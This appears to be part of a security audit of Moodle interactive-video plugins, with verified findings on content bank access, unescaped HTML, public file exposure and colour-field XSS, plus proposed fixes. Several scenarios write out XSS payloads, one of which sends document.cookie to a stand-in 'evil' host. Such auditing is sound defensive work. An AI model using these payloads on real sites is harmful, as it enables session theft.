   - `/Users/uaiblaine/dev/moodle-mod_interactivevideo/plugins/contentbank/classes/form.php:68-69` — `contentid` is a hidden `PARAM_INT` element. Same at `plugins/contentbank/classes/fbform.php:57-58`.
   - `form.php:331-337` (`fbform.php:147-153`) — `validation()` only asserts `!empty($data['contentid'])`. No check that the content bank record's `contextid` is the course context the form was opened in.
   - The picker at `plugins/contentbank/classes/helper.php:117` (`$cb->search_contents('', $coursecontext->id)`) is a display-side filter only.
   - `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/base_form.php:163-176` — `process_dynamic_submission()` takes `get_data()` and writes it straight to `interactivevideo_items` (`update_record` line 171 / `insert_record` line 175). `contentid` is a real column (`db/install.xml:50`), so it is persisted verbatim. The only gate upstream is `base_form.php:43`, `require_capability('mod/interactivevideo:addinstance', ...)` — editingteacher/manager (`db/access.php:31-40`).
   - `main::create_instance()`'s check at `plugins/contentbank/classes/main.php:294` (`record_exists('contentbank_content', ...)`) is existence-only AND is on the flexbook/DND path, not the form path — it does not cover this.

2. The stored value drives playback, exactly as claimed.
   - `lib.php:1302-1345` — the hardened `interactivevideo_output_fragment_getcontent` deliberately rebuilds `$arg = (array) $item`, so `contentid` now comes from the row. That closed the learner-supplied variant but makes the stored row authoritative.
   - `plugins/contentbank/classes/main.php:123-148` — `get_content()` passes `$arg["contentid"]` to `get_contentbank_content()`, which calls `contentbank::get_content_from_id($id)`. Core's `get_content_from_id` (moodle-501 `public/contentbank/classes/contentbank.php:364-369`) does a bare `get_record` with no capability check, and `contenttype::get_view_content` (`public/contentbank/classes/contenttype.php:240-245`) only fires a viewed event. `content::is_view_allowed()` is never called by this plugin.
   - The embed URL carries the content's OWN context: `content::get_file_url()` uses `$this->content->contextid` (`public/contentbank/classes/content.php:374-381`), and `contenttype_h5p::get_view_content` hands it to `\core_h5p\player::display()`, which renders an iframe to `/h5p/embed.php?url=...`.

3. The system-context case does pass core's H5P check.
   - `public/h5p/classes/api.php:496-586` (`can_access_pluginfile_hash`) has branches for CONTEXT_USER, COURSECAT, BLOCK, COURSE and MODULE — and none for CONTEXT_SYSTEM. A system-context content bank file falls through to `return true`.

WHY THE SEVERITY DROPS AND THE IMPACT CLAIM IS WRONG:

The finding says this publishes "content the site administrator restricted to system content bank managers". Core does not restrict those bytes to managers. `public/lib/filelib.php:5234-5245` serves `contentbank`/`public` with nothing more than `require_login()` at CONTEXT_SYSTEM and COURSECAT, and `require_login($course)` at CONTEXT_COURSE. `moodle/contentbank:access` gates the browsing UI, not the file. So for a system-context item the only barrier this bypasses is URL obscurity (contextid/itemid/filepath/filename) — the plugin converts a guessable integer id into a rendered view.

And the scarier sibling scenario is refuted outright: for an item in another course, core blocks the read at `filelib.php:5241` (`require_login($course)`) and at `api.php:566-571` (`require_course_login($course, ...)`). A student of course A who is not in course B gets an H5P error, not the content. So this is not a cross-course exfiltration.

Net: a genuine missing-invariant defect of the same family the project already fixed on the fragment path, but the actor is a trusted course editor (`mod/interactivevideo:addinstance`) and the confidentiality delta over core's own posture is obscurity-only, limited to system/coursecat-context items. Worth fixing (compare `contentbank_content.contextid` against the form's course context in `validation()`, and enforce the same invariant in `main::get_contentbank_content()` at `plugins/contentbank/classes/main.php:137`), and it has a second, non-security consequence: `backup/moodle2/backup_interactivevideo_stepslib.php:150` annotates the file area from `context_course::instance($this->task->get_courseid())`, so a foreign `contentid` silently produces a broken backup/restore.

</details>

---

### Content bank item names and icon URLs are concatenated into HTML unescaped

**Where:** `plugins/contentbank/classes/helper.php:156`  
**Verdict:** PARTIALLY-CONFIRMED

helper::add_contentbank_elements builds the picker by string concatenation and passes it to `$mform->addElement('html', ...)` (line 179). `$content['name']` goes in raw at line 156, and `$content['icon']` is interpolated into a `style="background-image: url(...)"` CSS context at line 149 — neither passes format_string(), s() or clean_param(..., PARAM_URL). The AMD twin repeats it: plugins/contentbank/amd/src/util.js:162 and :167 inject `content.icon` into a src attribute and `content.name` into markup with no escaping, from the getitems response.

The name is user-authored (upload filename or the rename/editor title, stored as PARAM_TEXT), so it can carry markup. Core's own content bank UI renders these through Mustache and escapes them. Severity is low because with default archetypes the capabilities that let someone set a content bank name (contentbank:upload/useeditor/manageowncontent — all RISK_SPAM at most, none RISK_XSS) are held by the same editing-teacher role that already holds mod/interactivevideo:edit with RISK_XSS in that course; it becomes a real capability-boundary crossing only where an administrator has granted content bank rights to a role without interactivevideo edit rights.

**How it fails:** A user holding only moodle/contentbank:upload and :manageowncontent in course A renames a content bank item to `x<img src=x onerror=fetch('//evil/?c='+document.cookie)>`. Any teacher or manager who opens the add/edit dialog of a content bank interaction in that course renders the picker, and the script executes with their session — script execution obtained from capabilities that carry only RISK_SPAM.

<details><summary>Verification</summary>

The sink is real and exactly where claimed. `plugins/contentbank/classes/helper.php:156` concatenates `$content['name']` (from `core_contentbank\content::get_name()`, helper.php:123) straight into markup, helper.php:149 interpolates `$content['icon']` into an unquoted `style="background-image: url(...)"`, and the whole string is handed to `$mform->addElement('html', ...)` at helper.php:179 — mform's `html` element emits raw. The AMD twin repeats it: `plugins/contentbank/amd/src/util.js:162` (icon into `src="..."`) and `:167` (name into markup), appended with jQuery `.append()`, so an `onerror` handler fires. No `format_string()`, `s()` or `PARAM_URL` anywhere on that path. Both call sites of `add_contentbank_elements` (`plugins/contentbank/classes/form.php:73`, `plugins/contentbank/classes/fbform.php:61`) are the authoring dynamic form, gated by `require_capability('mod/interactivevideo:addinstance')` (`classes/form/base_form.php:44`), a RISK_XSS capability per `db/access.php:31-40` — so the victim is a teacher/manager/admin, not a learner. The WS feeding the JS (`plugins/contentbank/classes/external/getitems.php:66`) requires only `moodle/contentbank:access`, but the render path is still the edit modal.

The failure_scenario as written does NOT hold, on two counts.

1. Wrong writer capabilities and wrong path. `moodle/contentbank:manageowncontent` drives rename, and rename goes `contenttype::rename_content()` -> `content::set_name()` (`contentbank/classes/content.php:159`), which runs `clean_param($name, PARAM_TEXT)`. `param::clean_param_value_text()` (`lib/classes/param.php:838-899`) ends in `strip_tags()`, keeping only strictly-validated `<lang>`/`<span lang=".." class="multilang">` tags — no event attributes survive that regex. The candidate's literal `x<img src=x onerror=...>` is destroyed by rename. `moodle/contentbank:upload` is equally dead: the name there is `$file->get_filename()` (`contentbank/classes/contenttype.php:115`), and PARAM_FILE strips `&<>"\`|':\/` (`lib/classes/param.php:983`).

2. There IS a raw-store path, just a different one. `contenttype_h5p\form\editor::save_content()` sets `$cbrecord->name = json_decode($data->h5pparams)->metadata->title` (`contentbank/contenttype/h5p/classes/form/editor.php:156`) and passes it to `contenttype::create_content()`, which does `$entry->name = $record->name ?? ''` followed by `insert_record` (`contentbank/classes/contenttype.php:87,94`) with no cleaning. `h5pparams` is registered `PARAM_RAW` (`h5p/classes/editor.php:202-203`). So the real writer needs `moodle/contentbank:useeditor` + `contenttype/h5p:useeditor` and creates (not renames) an item whose H5P metadata title carries the payload. Core stores it raw safely because every core renderer passes it through `format_string()`; this plugin is the one that doesn't.

Privilege boundary: `moodle/contentbank:useeditor` carries only RISK_SPAM (`lib/db/access.php:2609-2617`), so a role granted content-bank authoring without `mod/interactivevideo:addinstance` gains script execution in a teacher's or admin's session — a genuine crossing. But the default archetypes hand `useeditor`, `upload` and `addinstance` to the same manager/coursecreator/editingteacher set, and an editingteacher already holds RISK_XSS in that course, so on stock permissions nobody gains anything they did not already have. "low" is the right severity, and the fix (format_string/s() server-side, a shared escape helper client-side, PARAM_URL on the icon) is cheap.

</details>

---

### local_ivofficeviewer copies uploaded documents into the 'public' file area, which is served without login

**Where:** `/Users/uaiblaine/dev/moodle-local_ivofficeviewer/classes/main.php:148`  
**Verdict:** PARTIALLY-CONFIRMED

resolve_document_url() looks for the item's file in the 'public' area and, when absent, copies it there from the private 'content' area with create_file_from_storedfile() at line 148; helper::save_office_data() does the same at save time (classes/helper.php:194-201). interactivevideo_pluginfile() (moodle-mod_interactivevideo/lib.php:497) deliberately skips require_login() for filearea 'public', so anything in that area is served to anonymous requests. The copy happens unconditionally, before the viewer choice is read at line 178 -- an item configured for a viewer that does not need an externally fetchable URL still gets a world-readable copy. The URL itself is then handed to a third party: build_viewer_embed_url() (helper.php:66-74) embeds it in a view.officeapps.live.com or docs.google.com request, so Microsoft/Google fetch the document and the URL leaves the site in the iframe src.

**How it fails:** A teacher uploads a restricted Word or Excel document as an office viewer interaction in a hidden or restricted-access course. On first view a copy lands in the 'public' area; anyone who obtains the pluginfile URL -- from the rendered iframe src, browser history, a proxy log, or the third-party viewer service -- downloads the document with no Moodle session at all.

<details><summary>Verification</summary>

Mechanism confirmed end to end, but the framing overstates it.

CONFIRMED: local_ivofficeviewer places the uploaded document in the 'public' file area — at save time in helper.php:194-201 (file_save_draft_area_files into both 'content' and 'public'), and as a legacy fallback in main.php:132-149 (create_file_from_storedfile at line 148, exactly as cited). mod_interactivevideo/lib.php:497-499 skips require_login() when $filearea is 'public' or 'posterimage' (identical in mod_flexbook/lib.php:405). Core does not backstop this: moodle-501/public/lib/filelib.php:5307-5317 delegates a CONTEXT_MODULE request straight to <modname>_pluginfile() with no require_login/require_course_login of its own (only the 'intro' area gets require_course_login at 5286). So the document is served to an anonymous request, ignoring course visibility, availability restrictions and $CFG->forcelogin, with no expiry. The failure scenario "anyone who obtains the URL downloads it with no Moodle session" holds.

REFUTED sub-claims:
1. "The copy happens unconditionally, before the viewer choice is read at line 178 — an item configured for a viewer that does not need an externally fetchable URL still gets a world-readable copy." False. helper::build_viewer_embed_url (helper.php:66-75) offers exactly two viewers, view.officeapps.live.com and docs.google.com, and normalize_viewer (helper.php:52-57) defaults everything to Office 365. There is no local/native viewer, so every file-sourced item requires a URL Microsoft or Google can fetch anonymously. The public copy is functionally required by the feature the teacher explicitly selected, not gratuitous.
2. "On first view a copy lands in the public area." Wrong timing — it lands at authoring time (helper.php:194-201); main.php:132-149 only fires for items saved before that code existed.

No injection or cross-context angle: interactivevideo_output_fragment_getcontent (mod_interactivevideo/lib.php:1302+) rebuilds $arg from the item row, so $arg['contextid'] and $arg['id'] in main.php:132/137 are the item's own, not caller-supplied. Cleanup exists too (ajax.php:155 deletes the public area on delete_item; helper.php:207 on switching to URL source). The cmid-means-instance-id trap does not apply here — nothing in this path resolves a cmid.

Residual real risk, which is why this is not a clean false positive: any enrolled student sees the pluginfile URL inside the iframe src and can pass a permanent, session-free download link outside the course, and the link survives unenrolment or the course being hidden. But the exposure requires knowing contextid/itemid/filename, and the document is by design handed to a third-party viewer anyway, so the correct remedy is an authoring-time warning plus a short-lived token, not removing the public copy. That places it at low, not medium.

Separately (outside this candidate, stronger case): local_ivhtmlviewer/classes/helper.php:141-147 writes the same duplicate into 'public', yet its main.php:114-137 serves from the authenticated 'content' area — that world-readable copy is never read by any code path and is pure gratuitous exposure.

</details>

---

### Attribute-injection XSS in the colour-picker labels of the annotation item forms

**Where:** `/Users/uaiblaine/dev/moodle-local_ivannotation/classes/items/hotspot.php:130`  
**Verdict:** PARTIALLY-CONFIRMED

The 'color' form element's label is built by concatenating $this->optional_param('color', '#fff', PARAM_TEXT) into a style attribute: '<span class="color-picker" style="background-color: ' . <param> . '"><input type="color"></span>'. Labels are emitted as raw HTML by moodleform, and PARAM_TEXT strips tags but preserves quotes, so the value can close the attribute and the span and open a new element. The same construction appears in local_ivannotation items shape.php:161,174, text.php:153,182,191 and textblock.php:196,229,238, and in local_ivinlineannotation items hotspot.php:128, shape.php:149,162, text.php:142,157,166 and textblock.php:183,215,224. set_data_for_dynamic_submission() populates the parameter from the stored item value, so a colour persisted by one author fires when another author reopens the item. The forms are gated on mod/interactivevideo:addinstance, so both the attacker and the victim are content authors -- but the item can also arrive in another course through the import/paste flow.

**How it fails:** Teacher A saves an annotation whose colour field is #fff"><img src=x onerror=alert(document.cookie)><span x=", or ships it in a course others import from. When teacher B (or a manager) opens that item's edit form, the payload executes in their session with their authoring privileges.

<details><summary>Verification</summary>

The defect exists but the described exploit and severity are wrong.

WHAT IS REAL (traced end to end):
1. Injection point. /Users/uaiblaine/dev/moodle-local_ivannotation/classes/items/hotspot.php:130-132 builds the element label as `get_string('color',…) . '<span class="color-picker iv-ml-2" style="background-color: ' . $this->optional_param('color', '#fff', PARAM_TEXT) . '"><input type="color"></span>'`. Same construction verified at ivannotation shape.php:161,174, text.php:153,182,191, textblock.php:196,229,238 and at ivinlineannotation hotspot.php:128, shape.php:149,162, text.php:142,157,166, textblock.php:183,215,224 — all 18 sites in the candidate exist.
2. Labels are emitted raw. core_renderer::mform_element() at /Users/uaiblaine/dev/moodle-502/public/lib/classes/output/core_renderer.php:4708 does `$label = $element->getLabel();` and :4737 puts it in the context unescaped; lib/form/templates/element-template.mustache:50 renders `{{{label}}}`; element-text.mustache inherits that template. So HTML in a label is intentional and unfiltered.
3. The value is attacker-controlled and reaches a second user. moodleform::optional_param() (lib/formslib.php:1822-1828) reads $this->_ajaxformdata first. The editor's edit path at /Users/uaiblaine/dev/moodle-local_ivannotation/amd/src/main.js:2099-2106 sets `formdata = JSON.parse(JSON.stringify(item.properties))` and passes it as the ModalForm `args`, i.e. the ajaxformdata — item.properties comes from the stored `content` JSON of the interactivevideo_items row (classes/main.php:92-112 leaves `color` untouched). ivinlineannotation does the same at amd/src/main.js:1529-1537. So teacher A's persisted colour is what renders in teacher B's label. Persistence itself is unsanitised for quotes: ajax.php:453-463 -> locallib.php:1123-1166 `quick_edit_field` only allowlists the column name and `set_field`s the value.

WHAT IS WRONG:
4. The stated payload cannot work. clean_param for PARAM_TEXT ends in strip_tags() (/Users/uaiblaine/dev/moodle-502/public/lib/classes/param.php:848-900, and the notags helper at :836-839), applied both on the way in (formslib.php:1824) and on save (ajax.php:461 `required_param('value', PARAM_TEXT)`); additionally main.js:1945 encodes `<`/`>` to entities before POSTing. `"><img src=x onerror=…>` is neutered at three points. The only surviving primitive is attribute injection inside the existing span — e.g. `#fff" onmouseover="…` — since quotes pass PARAM_TEXT and JSON round-tripping untouched. That still yields script execution, but it needs the victim to hover the colour swatch, not merely open the form.
5. Privilege boundary is inside Moodle's trusted-HTML band. db/access.php:31-32 and :41-42 in mod_interactivevideo declare `mod/interactivevideo:addinstance` and `mod/interactivevideo:edit` with `riskbitmask => RISK_XSS`, archetyped to manager and editingteacher. Both the actor and the victim are users Moodle already flags as trusted to inject HTML in that course. No learner path renders these labels — the item forms are gated by base_form::check_access_for_dynamic_submission (classes/form/base_form.php:42-44), and the player renders `prop.color` through jQuery .css()/.attr() (ivannotation main.js:1037, 1106, 1132), which is not an HTML sink.

RESIDUAL VALUE: the cross-course hop (a colour planted in course A fires when a teacher in course B imports the activity) and a site admin opening the item are genuine escalations past the RISK_XSS trust set, which is why this is not zero. The fix is trivial and worth doing: run the value through a hex-only sanitizer, or s()/clean_param(PARAM_ALPHANUMEXT) before concatenation, at all 18 sites. Severity corrected medium -> low.

</details>

---

## INFO

### manage.php serialises every interaction record of every activity in the course into the page for anyone holding the course-level manage capability

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/manage.php:266`  
**Verdict:** PARTIALLY-CONFIRMED

The list tab gates on mod/interactivevideo:manage at course level (line 33) and then iterates every interactivevideo instance from get_fast_modinfo (lines 160-164), reading the full interactivevideo_items rows for each (lines 227-234) and emitting them with `echo '<textarea id="listdata" ...>' . json_encode($list)` at line 266. `$item['items']` carries each interaction's complete stored payload, which for question/quiz/poll content types includes the answer data. The per-module capabilities are consulted only to set the edit/report action flags (lines 255-261) — never to decide whether the items are included — and cm->uservisible is not consulted either, so activities hidden or restricted from the viewer are included as well. json_encode escapes forward slashes by default, so there is no textarea break-out here; the issue is scope of disclosure, not injection.

**How it fails:** A role granted mod/interactivevideo:manage at course level but denied mod/interactivevideo:edit on specific activities (or restricted from seeing hidden ones) opens /mod/interactivevideo/manage.php?courseid=N&tab=list and reads the full interaction content, including answer keys, of every interactive video in the course from the page source.

<details><summary>Verification</summary>

The mechanical description of the code is accurate, but the privilege boundary the failure scenario depends on does not exist. Verified point by point.

WHAT IS TRUE (verified):
- manage.php:33 gates the whole page on mod/interactivevideo:manage at CONTEXT_COURSE.
- manage.php:158-167 takes `$modinfo->get_instances_of('interactivevideo')` and filters only on `deletioninprogress`. Core's `course_modinfo::get_instances_of()` (moodle-405/lib/modinfolib.php:293-298) returns `$this->instances[$modname]` verbatim — no uservisible filtering — so hidden and availability-restricted activities are included. Confirmed.
- manage.php:227-234 reads the full `interactivevideo_items` rows per instance, manage.php:249 assigns `$item['items'] = $items`, and manage.php:266 emits `json_encode($list)` into a hidden textarea. The per-module capability checks at manage.php:255-261 only set the `edit`/`editinteraction`/`report` action flags. Confirmed.
- The payload is genuinely dead weight: grep of amd/src/manage.js and templates/managelist.mustache finds no consumer of `row.items` at all — the only derived values (`activitycount`, `xp`, `count`, manage.php:238-251) are already computed server-side. So the rows are serialised for nothing.

WHY THE SECURITY CLAIM COLLAPSES:
1. The same raw rows are already available to students. ajax.php:109-122 (`get_items`) resolves the context from the instance and then requires only `mod/interactivevideo:view` — the archetype-student capability (db/access.php:77-87) — before echoing `interactivevideo_util::get_items()` (locallib.php:93-111), which is an unfiltered `$DB->get_records('interactivevideo_items', ['annotationid' => ...])`, same columns, no redaction of content/text1-3/char1-3. That endpoint is the learner playback path: amd/src/viewannotation.js:350 calls it during load. So whatever "answer data" lives in those columns is handed to every enrolled student who can watch the video. Disclosing it to a course-level manage holder is not an escalation.
2. The role separation in the scenario is not a default configuration. db/access.php:68-76 grants :manage to manager and editingteacher; db/access.php:41-49 grants :edit to exactly the same two archetypes at module level. Any default holder of :manage therefore already holds :edit on every module in the course and can read the identical rows via interactions.php / ajax.php `get_item`.
3. The hidden-activity angle needs the same non-default role. Core grants moodle/course:viewhiddenactivities (moodle-501/public/lib/db/access.php:1005-1013) and moodle/course:ignoreavailabilityrestrictions (ibid. 963-973) to manager/editingteacher/teacher, so for every default :manage holder every cm on the page is uservisible anyway — and `get_items` would serve them too, since `require_login($cm->course, false, $cm)` at ajax.php:117 only blocks non-uservisible modules.

RESIDUAL: the only real delta is a bespoke role holding course-level mod/interactivevideo:manage while lacking both mod/interactivevideo:edit and moodle/course:viewhiddenactivities; such a user would see item rows for hidden/restricted activities that ajax.php `get_items` would refuse them. That is a hygiene gap worth closing — drop `$item['items']` at manage.php:249 (nothing reads it) and skip non-`uservisible` cms in the filter at manage.php:162-164 — but it is not the "answer keys of every interactive video" disclosure described, and it crosses no boundary that ships by default. Severity corrected from low to info.

</details>

---
